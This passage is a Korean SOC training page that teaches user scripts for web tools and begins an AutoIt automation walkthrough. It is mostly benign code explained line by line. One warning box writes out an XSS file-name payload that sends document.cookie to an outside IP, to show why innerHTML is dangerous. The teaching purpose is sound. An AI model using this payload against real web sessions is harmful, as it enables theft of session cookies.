---
title: "웹 페이지와 데스크톱 고치기 — Tampermonkey·Greasemonkey 사용자 스크립트, AutoIt으로 하는 Windows 자동화, 알맞은 작은 도구 고르기"
tags:
  - training
  - blue-team
  - soc
  - automation
  - micro-automation
  - soc-operations
---

# 웹 페이지와 데스크톱 고치기 — Tampermonkey·Greasemonkey 사용자 스크립트, AutoIt으로 하는 Windows 자동화, 알맞은 작은 도구 고르기 { #javascript-autoit }

!!! abstract "이 페이지에서 다루는 것"
    앞 페이지는 분석가가 **치는 것**과 **찾아보는 것**을 고쳤습니다. 이 페이지는 마이크로 자동화 도구 중 가장 강력하면서 가장 손이 많이 가는 두 가지로 섹션을 마무리합니다. 하나는 <strong>사용자 스크립트(user script)</strong>입니다. 브라우저 확장 프로그램(Tampermonkey, Greasemonkey, Violentmonkey)이 정해 둔 페이지에 넣어 주는 작은 JavaScript 조각으로, 불편한 웹 도구를 마음대로 바꿀 수 있게 해 줍니다. 다른 하나는 <strong>AutoIt</strong>입니다. 키를 누르고, 버튼을 클릭하고, 칸을 채워서 데스크톱 프로그램을 대신 조작해 주는 Windows 스크립트 언어입니다. 완성된 사용자 스크립트 세 개를 한 줄씩 살펴봅니다. 메모마다 작은 삼각형 뒤에 숨겨 두는 사건 관리 도구에 "모두 펼치기" 버튼 달기, 경보 안의 모든 IP 주소 옆에 조회 링크 달기(정규 표현식을 토큰 하나씩 풀고, 경보 데이터에 절대 `innerHTML`을 쓰면 안 되는 이유까지), 아직 `<PLACEHOLDER>`가 남아 있는 양식은 저장을 막는 장치입니다. AutoIt 스크립트도 두 개 봅니다. 키 표기법 기초, 그리고 봉쇄 조치 CSV를 오래된 데스크톱 근무 일지 프로그램에 옮겨 적는 스크립트입니다. 그다음 입장을 바꿔 봅니다. 공격자도 AutoIt을 아주 좋아하기 때문에, 수상한 AutoIt 실행을 담은 Windows **이벤트 4688**을 읽고 우리 것과 구별하는 법을 봅니다. 마지막으로 알맞은 작은 도구를 고르는 결정표, 섹션 요약, 2026년 관점(Manifest V3와 Chrome의 확장 프로그램별 **Allow User Scripts** 스위치, ATT&CK T1059.010에 오른 AutoIt, 대안이 된 Power Automate와 AI 에이전트)을 다룹니다.

!!! note "표기"
    **[보충]** = 꼭 알아야 할 실무 보충, **[정정]** = 흔히 잘못 알려진 내용 정정, **[변경됨]**/**[주의]** = 최근 바뀐 점과 옛 방식대로 하면 위험한 점. 조직(Saltbush Freight), 호스트 이름, 사용자 이름, 사건 번호, 내부 URL, 페이지 구조, 파일 경로, "WatchLog" 데스크톱 프로그램, IP와 모든 소요 시간은 설명용 가상 값(`.example`, 문서용·사설 IP)입니다. 공개 도구 이름은 무엇을 하는지 설명하려고 쓴 것이고, 추천이 아닙니다.

## 한눈에 보는 핵심 8가지 { #key-points }

1. **사용자 스크립트**는 <strong>사용자 스크립트 관리자(user-script manager)</strong> 확장 프로그램(대부분의 브라우저에서 Tampermonkey, Firefox에서 Greasemonkey, 그리고 Violentmonkey)이 내가 고른 페이지에서 실행해 주는 작은 JavaScript 파일입니다. 웹 페이지를 어떤 식으로든 바꿀 수 있습니다. 접힌 것을 모두 펼치고, 버튼·링크·메뉴를 더하고, 저장 전에 칸을 검사합니다.
2. 모든 사용자 스크립트는 <strong>메타데이터 블록(metadata block)</strong>(`// ==UserScript==`)으로 시작합니다. `@match` 줄이 어느 페이지에서 돌지 정합니다. 최대한 **좁게** 잡으세요. `@grant none`은 확장 프로그램의 특별한 권한이 필요 없다는 뜻입니다.
3. 내가 바꿀 수 없는 도구가 쓰기 불편할 때 사용자 스크립트가 답입니다. "모두 펼치기" 버튼 하나가 큰 사건마다 20번 넘는 클릭을 대신합니다. 하지만 도구에 설정, API, 업체 수정이 있다면 사용자 스크립트는 답이 **아닙니다**. 그쪽을 먼저 해 보세요.
4. 경보와 사건 데이터는 **공격자가 정할 수 있는 글**입니다. 그 글로 `innerHTML`을 써서 HTML을 만드는 사용자 스크립트는 SOC 세션 안에서 공격자의 스크립트를 실행시킬 수 있습니다. 요소는 `createElement`로 만들고 `textContent`로 글을 넣고, 값은 `encodeURIComponent`로 URL 인코딩하세요.
5. 사용자 스크립트는 **페이지의 모든 것에 접근하는 코드**입니다. 검토하고, 팀 저장소에 두고, 버전을 고정하고, 공개 모음집의 아무 스크립트나 SOC 브라우저에 설치하지 마세요.
6. **AutoIt**은 무료 Windows 스크립트 언어로, 프로그램을 실행하고, 창을 기다리고, 키 입력을 보내고, 컨트롤을 클릭하고, 파일을 읽고 쓰는 등 훨씬 많은 일을 합니다. 웹 화면도 API도 없는 <strong>설치형 프로그램(thick client)</strong>을 위한 마지막 수단입니다.
7. AutoIt에서는 무작정 보내는 키 입력(`Send`)과 고정된 쉬기(`Sleep`)보다 **컨트롤** 함수(`ControlSetText`, `ControlClick`)와 **창 기다리기**(`WinWaitActive`)를 쓰세요. 창이 움직이거나 늦게 떠도 정확한 칸에 들어갑니다.
8. 공격자도 AutoIt을 많이 씁니다(ATT&CK **T1059.010**). 우리 스크립트는 알려지고 승인된 경로에서만 돌리세요. 그래야 사용자의 `Temp` 폴더에서 실행된 `AutoIt3.exe`(Windows **이벤트 4688** / Sysmon **이벤트 1**)가 마땅히 그래야 하듯 경보로 눈에 띕니다.

## SOC에서 왜 중요한가 { #why }

SOC 도구는 대부분 직접 만든 게 아니라 사 온 것이라서, 그 설계를 그대로 안고 살아야 합니다. 메모를 전부 접은 채로 여는 사건 관리 도구, 클릭할 수 없는 IP 주소가 줄줄이 있는 경보 화면, 호스트 이름 칸에 `<HOST>`가 그대로 있어도 기꺼이 저장하는 종료 양식, 규제 때문에 아직도 손으로 채워야 하는 수십 년 된 데스크톱 프로그램. 이런 건 올해 안에 업체가 고쳐 주지도 않고, SOAR 프로젝트로 삼기엔 너무 작습니다. 그냥 사건마다 조금씩 느려지고 근무마다 조금씩 짜증이 쌓일 뿐입니다. [인적 자본 모델](../soc-life/burnout-human-capital.md)은 이게 시간이 지나면 어떻게 되는지 분명히 말해 줍니다. 내가 어찌할 수 없는 마찰은 사기를 깎고, 창의성 — 그 마찰을 직접 고치는 것 — 이 고리를 좋은 방향으로 되돌리는 힘 가운데 하나입니다.

사용자 스크립트와 AutoIt을 쓰면 분석가 한 명이 **팀 전체를 위해** 그 마찰을 고칠 수 있고, 대개 오후 한나절이면 됩니다. 동시에 이것들은 가장 민감한 도구 안에서 내 권한으로 도는 진짜 코드이므로, 다른 코드와 똑같이 조심해서 다뤄야 합니다. 그리고 공격자가 바로 같은 기법을 쓰기 때문에, 이걸 이해하면 더 빠른 분석가가 될 뿐 아니라 더 나은 탐지자도 됩니다.

## 사용자 스크립트: 아무 웹 페이지나 바꾸기 { #user-scripts }

### 기본 생각 { #user-scripts-idea }

비유를 들어 보겠습니다. 웹 페이지는 남이 인쇄해서 건네준 서식 같은 겁니다. 다시 인쇄할 수는 없지만, 그 위에 투명한 비닐을 한 장 덮고 내 메모, 화살표, 추가 칸을 그려 넣을 수는 있습니다. 사용자 스크립트가 바로 그 비닐입니다. 서버에 있는 원래 페이지는 그대로지만, **내 브라우저 안에서는** 페이지가 열릴 때마다 스크립트가 원하는 부분을 다시 그립니다.

기술적으로 보면, <strong>사용자 스크립트 관리자</strong>라는 브라우저 확장 프로그램이 내가 방문하는 페이지를 지켜봅니다. 페이지 주소가 스크립트의 규칙과 맞으면, 관리자가 그 스크립트의 JavaScript를 페이지에 <strong>주입(inject)</strong>합니다. 그러면 스크립트는 페이지 자신의 JavaScript가 할 수 있는 일은 뭐든 할 수 있습니다. 페이지 요소(DOM, 브라우저가 들고 있는 페이지의 살아 있는 구조)를 읽고 바꾸고, 버튼과 링크를 더하고, 클릭과 키에 반응하고, 페이지 자체 함수를 부를 수도 있습니다.

흔히 쓰는 관리자는 이렇습니다.

| 관리자 | 브라우저 | 참고 |
| --- | --- | --- |
| Tampermonkey | Chrome, Edge, Firefox, Safari, Opera | 가장 널리 쓰임. 무료, 소스 비공개. 기업 환경에 맞는 기능이 있음 |
| Greasemonkey | Firefox 전용 | 최초의 사용자 스크립트 관리자, 오픈 소스 |
| Violentmonkey | Chrome, Edge, Firefox | 오픈 소스, 더 가벼움 |

메타데이터 형식이 같아서, 한 관리자용으로 쓴 스크립트는 대개 다른 관리자에서도 동작합니다. Greasy Fork 같은 공개 모음집에는 미리 만든 스크립트가 수천 개 있습니다. 남들이 문제를 어떻게 푸는지 **배우는** 데는 유용하지만, SOC PC에 설치하는 문제는 아래 주의 사항을 꼭 읽어 보세요.

### 사용자 스크립트로 고칠 수 있는 것 { #user-scripts-uses }

- **접힌 것 모두 펼치기** — 메모, 로그 항목, 상세 패널을 20번이 아니라 한 번 클릭으로.
- **버튼, 아이콘, 링크 더하기** — IP마다 조회 링크, "사건 메모로 복사" 버튼, 경보에서 해당 자산 기록으로 가는 링크.
- **나만의 메뉴 더하기** — 스크립트가 `GM_registerMenuCommand`로 등록한 항목을 Tampermonkey가 도구 모음 메뉴에 보여 줍니다. 스크립트가 페이지 안에 오른쪽 클릭 메뉴 비슷한 것을 직접 만들 수도 있습니다.
- **칸 검사하기** — 값이 빠졌거나 아직 자리 표시자가 남은 양식은 저장을 막습니다.
- **강조하기** — 심각도에 따라 줄에 색 칠하기, 내부·외부 IP 구분하기, "나에게 배정된" 사건 눈에 띄게 하기.
- **배치 바꾸기** — 어수선한 페이지에서 늘 필요한 칸 세 개를 맨 위로 올리기.

이 섹션 목록에서 쉬운 기법은 아닙니다. JavaScript를 조금 읽을 줄 알고 페이지가 어떻게 짜여 있는지 이해해야 하니까요. 하지만 내가 어찌할 수 없는 도구를 고칠 **유일한** 방법일 때가 있습니다.

### 메타데이터 블록 { #metadata }

모든 사용자 스크립트는 관리자에게 이 스크립트가 무엇이고 어디서 돌아야 하는지 알려 주는 주석 블록으로 시작합니다. 아래 첫 번째 예제의 머리 부분입니다.

```javascript
// ==UserScript==
// @name         Saltbush cases — expand all notes
// @namespace    https://soc.saltbush.example/userscripts
// @version      1.2
// @description  Adds an Expand/Collapse all button to case note pages
// @match        https://cases.saltbush.example/case/*/notes
// @grant        none
// @run-at       document-idle
// ==/UserScript==
```

한 줄씩 보겠습니다.

- `// ==UserScript==`와 `// ==/UserScript==` — 시작과 끝 표시입니다. 그 사이는 브라우저가 아니라 관리자가 읽습니다.
- `@name` — 관리자 목록에 보이는 이름입니다. 조직과 도구 이름으로 시작하면 검토하는 사람이 무엇을 위한 건지 바로 압니다.
- `@namespace` — `@name`과 합쳐서 스크립트를 유일하게 만듭니다. 그래서 다른 작성자의 같은 이름 스크립트가 서로 덮어쓰지 않습니다. 내가 관리하는 아무 URL이면 됩니다.
- `@version` — 관리자가 업데이트가 더 새것인지 판단할 때 씁니다. 스크립트를 고칠 때마다 올리세요.
- `@description` — 무엇을 하는지 한 문장.
- `@match https://cases.saltbush.example/case/*/notes` — **가장 중요한 줄입니다.** 주소가 이 패턴에 맞는 페이지에서만 스크립트가 돕니다. `*`는 "여기엔 아무거나"라는 뜻이라서 `/case/48213/notes`와 `/case/50117/notes`에는 맞지만, `/case/48213/close`나 다른 사이트에는 맞지 않습니다. 귀찮다고 `@match *://*/*`라고 쓰면, 은행과 사내 로그인(ID 공급자) 페이지까지 포함해 내가 방문하는 **모든** 페이지에 코드를 넣게 됩니다.
- `@grant none` — 관리자의 특별한 함수(예: 다른 사이트로 요청을 보낼 수 있는 `GM_xmlhttpRequest`)를 하나도 요청하지 않습니다. 페이지 자체 JavaScript와 똑같은 권한으로만 돕니다. 필요할 때만 권한을 요청하고, 권한을 잔뜩 요구하는 스크립트는 경고 신호로 보세요.
- `@run-at document-idle` — 페이지가 다 열린 뒤에 실행해서, 스크립트가 찾는 요소가 이미 있게 합니다.

### 예제 1 — "메모 모두 펼치기" { #expand-all }

Saltbush Freight의 사건 관리 도구는 모든 사건을 메모가 전부 **접힌** 상태로 엽니다. 메모마다 제목과 작은 삼각형만 보이고, 삼각형을 눌러야 내용을 읽을 수 있습니다. 피싱 캠페인 사건 하나에 메모가 34개입니다. 지난 기록을 읽으려면 작고 정확한 클릭을 34번 해야 하고, 인수인계 때 다시 접으려면 또 34번입니다. 분석가 한 명이 이 스크립트를 써서 팀과 나눕니다.

먼저 사건 페이지에서 브라우저 개발자 도구(F12 → Elements)를 열고 메모가 어떻게 생겼는지 찾습니다.

```html
<div class="note collapsed" data-note-id="9921">
  <span class="note-toggle">▸</span>
  <span class="note-title">2026-11-30 21:14Z — isolated WKS-FIN-07 via EDR</span>
  <div class="note-body">…</div>
</div>
```

즉 메모는 모두 `note` 클래스를 가진 `div`이고, 접힌 메모에는 `collapsed` 클래스가 하나 더 붙고, 클릭하는 삼각형은 `note-toggle` 클래스입니다. 스크립트가 알아야 할 건 이게 전부입니다.

```javascript
(function () {
  'use strict';

  const btn = document.createElement('button');
  btn.textContent = 'Expand all notes';
  btn.style.cssText = 'position:fixed;top:8px;right:8px;z-index:9999';

  let expanded = false;

  btn.addEventListener('click', () => {
    expanded = !expanded;
    document.querySelectorAll('.note').forEach((note) => {
      const collapsed = note.classList.contains('collapsed');
      if (collapsed === expanded) {
        note.querySelector('.note-toggle').click();
      }
    });
    btn.textContent = expanded ? 'Collapse all notes' : 'Expand all notes';
  });

  document.body.appendChild(btn);
})();
```

한 줄씩 보겠습니다.

- `(function () { ... })();` — 코드를 바로 실행되는 함수로 감쌉니다. 안의 변수는 바깥에서 안 보이므로 페이지 자체 변수와 부딪치지 않습니다.
- `'use strict';` — JavaScript가 실수에 더 엄격해집니다(예: 선언하지 않은 변수를 쓰면 조용히 전역 변수를 만드는 대신 오류가 납니다). 모든 스크립트에 넣는 좋은 습관입니다.
- `document.createElement('button')` — 새 버튼 요소를 만듭니다. 아직 화면에는 없고 메모리에만 있습니다.
- `btn.textContent = 'Expand all notes';` — 버튼 글자를 정합니다. `textContent`는 값을 언제나 그냥 글자로 다루고 HTML로 해석하지 않습니다(이게 왜 중요한지는 예제 2에서 봅니다).
- `btn.style.cssText = 'position:fixed;top:8px;right:8px;z-index:9999';` — 버튼을 창 오른쪽 위 구석, 다른 모든 것 위에 고정합니다. 스크롤을 얼마나 내려도 보입니다.
- `let expanded = false;` — 지금 상태를 기억합니다. 메모를 모두 펼친 상태인가, 모두 접은 상태인가?
- `btn.addEventListener('click', () => { ... });` — 버튼을 누를 때마다 안의 코드가 돕니다.
- `expanded = !expanded;` — 상태를 뒤집습니다. 첫 클릭이면 `true`(모두 펼치고 싶음)가 됩니다.
- `document.querySelectorAll('.note')` — 페이지에서 `note` 클래스를 가진 요소를 모두 찾고, `.forEach((note) => {...})`가 다음 줄들을 메모마다 한 번씩 실행합니다.
- `const collapsed = note.classList.contains('collapsed');` — 이 메모가 지금 접혀 있나?
- `if (collapsed === expanded)` — 유일하게 머리를 쓴 줄입니다. 모두 **펼치고** 싶다면(`expanded`가 `true`) **접힌** 메모(`collapsed`가 `true`)를 눌러야 합니다. 모두 **접고** 싶다면(`expanded`가 `false`) **펼쳐진** 메모(`collapsed`가 `false`)를 눌러야 합니다. 두 경우 모두, 두 값이 같을 때만 그 메모를 누르면 됩니다.
- `note.querySelector('.note-toggle').click();` — 그 메모의 삼각형을 눌러 줍니다. 그냥 `collapsed` 클래스를 지우면 안 될까요? 많은 도구가 삼각형을 누르는 **순간** 메모 본문을 불러오기 때문입니다. 클래스만 지우면 빈 상자가 보일 수 있습니다. 진짜 컨트롤을 눌러 주면 도구가 평소에 하던 일을 그대로 합니다.
- `btn.textContent = expanded ? 'Collapse all notes' : 'Expand all notes';` — 버튼 글자를 **다음** 클릭이 할 일로 바꿉니다.
- `document.body.appendChild(btn);` — 마지막으로 버튼을 페이지에 붙입니다.

화면에서는 이렇게 보입니다. 사건 페이지가 예전과 똑같이 열리고, 오른쪽 위 구석에 작은 **Expand all notes** 버튼이 하나 생깁니다. 한 번 누르면 메모 34개가 시간 순서대로 모두 펼쳐지고, 버튼은 **Collapse all notes**로 바뀝니다. 큰 사건이라면 누가 사건을 읽을 때마다 30번 넘는 클릭을 아끼고, 그만큼 중요한 건, 클릭하다 지쳐서 17번 메모를 건너뛰는 사람이 없어진다는 점입니다.

설치 방법: Tampermonkey 대시보드에서 **새 스크립트 만들기**를 고르고, 파일 전체(메타데이터 블록 + 코드)를 붙여 넣고 저장합니다. 팀에서는 내부 저장소에서 배포하세요([팀에서 스크립트 관리하기](#team-scripts) 참고).

### 예제 2 — 모든 IP 옆에 조회 링크를, 안전하게 { #ip-links }

SIEM 경보 페이지는 필드를 표로 보여 주지만, IP 주소는 그냥 글자입니다. 조회할 때마다 선택 → 복사 → 자산 데이터베이스 열기 → 붙여 넣기를 해야 합니다. 이 스크립트는 IPv4 주소가 들어 있는 칸마다 뒤에 작은 링크 두 개를 붙입니다. 하나는 내부 자산 데이터베이스, 하나는 24시간 SIEM 검색입니다.

```javascript
// ==UserScript==
// @name         Saltbush SIEM — internal lookup links on alerts
// @namespace    https://soc.saltbush.example/userscripts
// @version      1.0
// @match        https://siem.saltbush.example/alert/*
// @grant        none
// ==/UserScript==

(function () {
  'use strict';

  const ipv4 = /\b(?:\d{1,3}\.){3}\d{1,3}\b/;
  const lookups = [
    ['asset', 'https://cmdb.saltbush.example/search?ip='],
    ['24h',   'https://siem.saltbush.example/search?range=24h&q='],
  ];

  document.querySelectorAll('td.field-value').forEach((cell) => {
    const m = cell.textContent.match(ipv4);
    if (!m) return;
    for (const [label, base] of lookups) {
      const a = document.createElement('a');
      a.href = base + encodeURIComponent(m[0]);
      a.textContent = ' [' + label + ']';
      a.target = '_blank';
      a.rel = 'noopener';
      cell.appendChild(a);
    }
  });
})();
```

정규 표현식부터 토큰 하나씩 풀어 보겠습니다. `\b(?:\d{1,3}\.){3}\d{1,3}\b`:

| 토큰 | 뜻 |
| --- | --- |
| `\b` | <strong>단어 경계(word boundary)</strong>. "단어" 문자(글자, 숫자, 밑줄)가 시작하는 곳에서만 일치를 시작합니다. 더 긴 숫자의 한가운데서 시작하지 않게 해 줍니다 |
| `(?:` … `)` | **캡처하지 않는** 묶음. 바로 뒤의 반복 횟수를 안쪽 전체에 적용하려고만 씁니다 |
| `\d{1,3}` | 숫자 1~3개 |
| `\.` | 진짜 점 문자(그냥 `.`은 "아무 문자"라는 뜻) |
| `{3}` | "숫자 다음 점" 묶음을 정확히 세 번: `203.` `0.` `113.` |
| `\d{1,3}` | 마지막 옥텟: 숫자 1~3개 |
| `\b` | 다시 단어 경계. `203.0.113.88`에는 맞지만 뒤에 숫자가 더 이어지면 맞지 않게 합니다 |

칸에 들어 있을 만한 글로 시험해 봅니다.

| 칸 내용 | 일치? | 이유 |
| --- | --- | --- |
| `203.0.113.88` | ✅ `203.0.113.88` | 점으로 나뉜 숫자 묶음 네 개 |
| `src=10.40.0.5:51544` | ✅ `10.40.0.5` | `:`는 단어 문자가 아니라서 경계가 성립하고, 포트는 빠집니다 |
| `198.51.100` | ❌ | 묶음이 세 개뿐 |
| `wks-fin-07` | ❌ | 숫자와 점 패턴이 없음 |
| `build 10.0.19045.1` | ❌ | `19045`는 다섯 자리라서 `\d{1,3}`이 받을 수 없고, 그 안에는 경계도 없어서 어느 위치에서 시작해도 안 맞습니다 |
| `agent/1.2.3.4` | ✅ `1.2.3.4` — **잘못된 일치** | 네 부분으로 된 버전 번호는 이 패턴에게 IP와 똑같아 보입니다 |
| `999.1.1.1` | ✅ — 하지만 진짜 IP가 아님 | 이 패턴은 각 옥텟이 0~255인지 검사하지 않습니다 |

마지막 두 줄은 일부러 넣은 교훈입니다. 이 패턴은 **편의용 링크를 만드는 데는 충분합니다.** 버전 번호 옆에 엉뚱한 링크가 하나 생겨도 손해가 없고, `999.1.1.1`을 조회하면 그냥 결과가 안 나올 뿐입니다. 하지만 탐지 규칙이나 차단 스크립트라면 이걸로는 **부족합니다.** 그때는 옥텟마다 범위를 검사하거나, 더 좋게는 제대로 된 IP 해석 함수를 써야 합니다. [정규 표현식 페이지](../detection-rules/alerting-methods-regex.md)에서 본 것과 같은 교훈이죠. 얼마나 정밀해야 하는지는 그 일치를 어디에 쓰느냐에 달렸습니다.

이제 코드입니다.

- `const lookups = [[label, base], ...]` — 조회마다 이름표 하나와 값이 들어갈 자리 직전까지의 URL. [앞 페이지](forms-keywords.md#keyword-set)의 스마트 키워드 템플릿과 같은 생각입니다. 둘 다 **내부** 시스템이라서, 스크립트는 조직 밖으로 아무것도 보내지 않습니다.
- `document.querySelectorAll('td.field-value')` — `field-value` 클래스를 가진 표의 칸 전부(앞에서처럼 개발자 도구로 찾았습니다).
- `const m = cell.textContent.match(ipv4); if (!m) return;` — 칸의 글을 읽고 IP를 찾습니다. 없으면 그 칸은 건너뜁니다.
- `document.createElement('a')` — 링크 요소를 만듭니다.
- `a.href = base + encodeURIComponent(m[0]);` — 링크 주소는 기본 URL 뒤에 **URL 인코딩한** IP를 붙인 것입니다. IP라면 바뀌는 게 없지만, 나중에 이 스크립트를 사용자 이름이나 URL에 다시 쓰면 `&`나 `=` 같은 문자가 주소를 망가뜨리지 않습니다.
- `a.textContent = ' [' + label + ']';` — 보이는 글자를 그냥 글자로 넣습니다.
- `a.target = '_blank'; a.rel = 'noopener';` — 새 탭에서 열고, 새 페이지가 경보 페이지를 거꾸로 건드릴 수 있는 연결을 끊습니다.
- `cell.appendChild(a);` — 칸 맨 뒤에 링크를 붙입니다.

화면에서는 `203.0.113.88`이라고만 있던 칸이 `203.0.113.88 [asset] [24h]`로 바뀝니다. <strong>[24h]</strong>를 누르면 새 탭에서 `https://siem.saltbush.example/search?range=24h&q=203.0.113.88`가 열립니다.

!!! danger "이 스크립트가 절대 `innerHTML`을 쓰지 않는 이유"
    `cell.innerHTML += ' <a href="' + base + m[0] + '">[asset]</a>'`라고 쓰면 더 짧습니다. 그러지 마세요. 경보 안의 모든 것 — 사용자 에이전트, URL 경로, 메일 제목, 파일 이름, DNS 질의 — 은 **공격자가 고를 수 있습니다.** 공격자가 파일 이름을 `invoice<img src=x onerror="fetch('https://203.0.113.50/c?'+document.cookie)">.pdf`로 지었고, 경보가 그 이름을 보여 준다고 해 봅시다. 칸의 글을 읽어서 `innerHTML`로 다시 써 넣는 스크립트는 그 글을 진짜 HTML 요소로 바꿔 버리고, 그 `onerror` 코드가 **분석가의 SIEM 세션 안에서** 실행됩니다. 세션 쿠키를 공격자에게 보낼 수도 있습니다(T1539, 웹 세션 쿠키 탈취와 같은 결과). SIEM 자체는 글을 안전하게 처리(이스케이프)했는데, 내 사용자 스크립트가 그 보호를 되돌려 버린 겁니다. 모든 SOC 사용자 스크립트의 규칙: 요소는 `createElement`로 만들고, 글은 `textContent`로 넣고, 링크는 `encodeURIComponent`를 거쳐 `href`로 넣고, 페이지의 글을 `innerHTML`, `eval`, `document.write`에 절대 넘기지 마세요.

### 예제 3 — 자리 표시자가 남은 양식은 저장 막기 { #placeholder-guard }

앞 페이지의 [양식 채우기 프로필](forms-keywords.md#form-profiles)은 분석가가 바꿔 넣을 수 있게 `<HOST>`, `<USER>` 같은 일부러 못생긴 자리 표시자를 남깁니다. 사건 관리 도구에는 검사 기능이 없어서, 가끔 `Affected host: <HOST>`인 채로 사건이 종료됩니다. 이 스크립트가 종료 페이지에서 그걸 막습니다.

```javascript
// @match        https://cases.saltbush.example/case/*/close
(function () {
  'use strict';
  const form = document.querySelector('form#closure');
  if (!form) return;

  form.addEventListener('submit', (e) => {
    const bad = [...form.querySelectorAll('input, textarea')]
      .filter((f) => /<[A-Z ]+>/.test(f.value));
    if (bad.length > 0) {
      e.preventDefault();
      bad.forEach((f) => { f.style.outline = '3px solid red'; });
      alert(bad.length + ' field(s) still contain a <PLACEHOLDER>. Fill them in before closing.');
    }
  });
})();
```

- `document.querySelector('form#closure')` — 종료 양식(`id`가 `closure`)입니다. `if (!form) return;`은 페이지 구조가 언젠가 바뀌면 조용히 멈추게 합니다.
- `form.addEventListener('submit', (e) => {...})` — 양식이 전송되기 직전에 돕니다.
- `[...form.querySelectorAll('input, textarea')]` — 양식 안의 모든 입력 칸과 글 상자를, 걸러 낼 수 있게 보통 배열로 바꿉니다.
- `.filter((f) => /<[A-Z ]+>/.test(f.value))` — 값 안에 `<`, 대문자나 공백 하나 이상, `>`가 있는 칸만 남깁니다. `<HOST>`, `<USER>`, `<FIRST NAME>`이 걸립니다. `a < b`나 소문자인 `<br>` 같은 평범한 글은 안 걸립니다.
- `e.preventDefault();` — 저장을 취소합니다.
- `f.style.outline = '3px solid red'` — 문제 있는 칸마다 빨간 테두리를 칩니다.
- `alert(...)` — 분석가에게 이유를 알려 줍니다.

화면에서는 이렇습니다. 호스트 칸에 `<HOST>`가 남은 채로 **Close case**를 누르면, 아무것도 저장되지 않고 그 칸에 빨간 테두리가 생기고, `1 field(s) still contain a <PLACEHOLDER>. Fill them in before closing.`이라는 대화 상자가 뜹니다.

!!! tip "[보충] 사용자 스크립트는 편의 장치이지 통제 수단이 아니다"
    이 검사는 **내** 브라우저에서, 스크립트가 설치돼 있을 때만 돕니다. 스크립트가 없는 분석가나 API 클라이언트는 여전히 자리 표시자를 저장할 수 있습니다. 도구 담당자에게 진짜 통제 수단인 **서버 쪽** 검사를 요청하는 동안 쓰는 임시 해결책으로 쓰고, 그 요청이 왜 중요한지 보여 주는 근거로 삼으세요.

### 팀에서 사용자 스크립트 관리하기 { #team-scripts }

팀 전체의 시간을 아껴 주는 사용자 스크립트는 금세 팀이 **의지하는** 것이 되고, 동시에 사건 관리 도구에 완전히 접근하는 것이 됩니다. 코드처럼 다루세요.

- **스크립트를 팀 저장소에 두고**, 바꿀 때는 검토를 거치고, 설치도 거기서 합니다. Tampermonkey는 `@updateURL`/`@downloadURL`로 새 버전을 확인할 수 있습니다. 공개 사이트가 아니라 내부 저장소를 가리키게 하세요.
- **`@match`는 좁게, 가능하면 `@grant none`**, 검토하지 않은 외부 요청은 없게.
- **깨질 걸 각오하세요.** 업체가 페이지 HTML을 바꾸면 `.note-toggle`이 사라질 수 있습니다. 스크립트가 조용히 실패하게 쓰고(`if (!form) return;` 같은 방식), 어떤 도구 버전에서 시험했는지 스크립트 안에 적어 두세요.
- **진짜 해결책을 먼저.** 사건 관리 도구에 메모를 기본으로 펼치는 설정, API, 업체 기능 요청 절차가 있다면 그걸 쓰세요. 사용자 스크립트는 그때까지 건너가는 다리입니다.
- **브라우저 정책을 알아 두세요.** 많은 조직이 사용자 스크립트 관리자를 기본으로 막습니다. 관리자와 스크립트를 승인받고, 관리형 브라우저 정책으로 배포하세요.

## AutoIt: Windows 데스크톱 프로그램 자동화 { #autoit }

### 언제 필요한가 { #autoit-when }

지금까지는 모두 브라우저 안의 이야기였습니다. 하지만 SOC 일 중 일부는 아직도 **설치형 프로그램**에서 일어납니다. Windows에 깔리고, 자기 창과 버튼이 있고, 스크립트로 건드릴 웹 페이지가 없는 프로그램이죠. 오래된 자산 관리 도구, 업체의 관리 콘솔, 손으로 채워야 하는 규제용 근무 일지, 옛날 티켓 클라이언트 같은 것들입니다. 그런 프로그램에 API도 가져오기 기능도 없다면, 남은 방법은 **컴퓨터가 사람처럼 프로그램을 조작하게** 하는 것입니다. 프로그램을 켜고, 창을 기다리고, 버튼을 누르고, 칸에 입력하는 거죠.

**AutoIt**이 바로 그걸 위한 무료 스크립트 언어입니다. 프로그램을 실행하고, 창을 기다렸다가 조작하고, 키 입력과 마우스 동작을 보내고, 특정 컨트롤을 채우고 클릭하고, 파일을 읽고 쓰고, 간단한 GUI 메뉴와 대화 상자를 직접 보여 주고, 네트워크와 통신하는 등 훨씬 많은 일을 합니다. 스크립트는 평범한 텍스트 파일(`.au3`)이고 `AutoIt3.exe`가 실행합니다. 단독 실행 파일(`.exe`)로 컴파일할 수도 있습니다. 처음엔 어려워 보이지만, 함수 몇 개가 일의 대부분을 하고, 열몇 줄로도 많은 걸 할 수 있습니다.

비유하자면, 사용자 스크립트가 웹 양식 하나 위에 덮은 비닐이라면, AutoIt은 내 키보드 앞에 앉은 참을성 많은 로봇입니다. 이 로봇은 어떤 프로그램이든 다룰 수 있지만, 내가 가르쳐 준 것만 압니다. 창이 늦게 뜨거나 칸이 옮겨 가면, 먼저 확인하라고 가르치지 않은 이상 엉뚱한 곳에 기꺼이 입력해 버립니다.

### 예제 1 — 기초와 키 표기법 { #autoit-basics }

이 짧은 스크립트는 메모장을 열고, 오늘 날짜로 근무 인수인계 제목을 쓰고, 전부 선택해서 클립보드에 복사합니다.

```autoit
Run("notepad.exe")
WinWaitActive("[CLASS:Notepad]", "", 10)
Send("Shift handover " & @YEAR & "-" & @MON & "-" & @MDAY & "{ENTER}")
Send("Open cases: IR-4502, IR-4511{ENTER}")
Sleep(300)
Send("^a")
Send("^c")
```

한 줄씩 보겠습니다.

- `Run("notepad.exe")` — 프로그램을 실행하고 곧바로 다음 줄로 넘어갑니다. 창이 뜰 때까지 **기다리지 않습니다.**
- `WinWaitActive("[CLASS:Notepad]", "", 10)` — 클래스가 `Notepad`인 창이 활성화될 때까지 최대 10초 기다립니다. `[CLASS:...]`는 창을 제목이 아니라 내부 클래스 이름으로 찾습니다. 제목은 바뀌니까요("Untitled - Notepad", "notes.txt - Notepad"). 이 줄이 없으면 다음 키 입력이 그때 포커스를 가진 창 — SIEM, 메일, 채팅 — 으로 갈 수 있습니다.
- `Send("Shift handover " & @YEAR & "-" & @MON & "-" & @MDAY & "{ENTER}")` — 키보드로 치듯 글을 입력합니다. `&`는 문자열을 잇고, `@YEAR`, `@MON`, `@MDAY`는 오늘 날짜를 주는 내장 매크로입니다(로컬 시간입니다. UTC 시각이 필요하면 날짜 함수를 쓰거나 받는 도구가 시각을 찍게 하세요). `{ENTER}`는 Enter 키입니다.
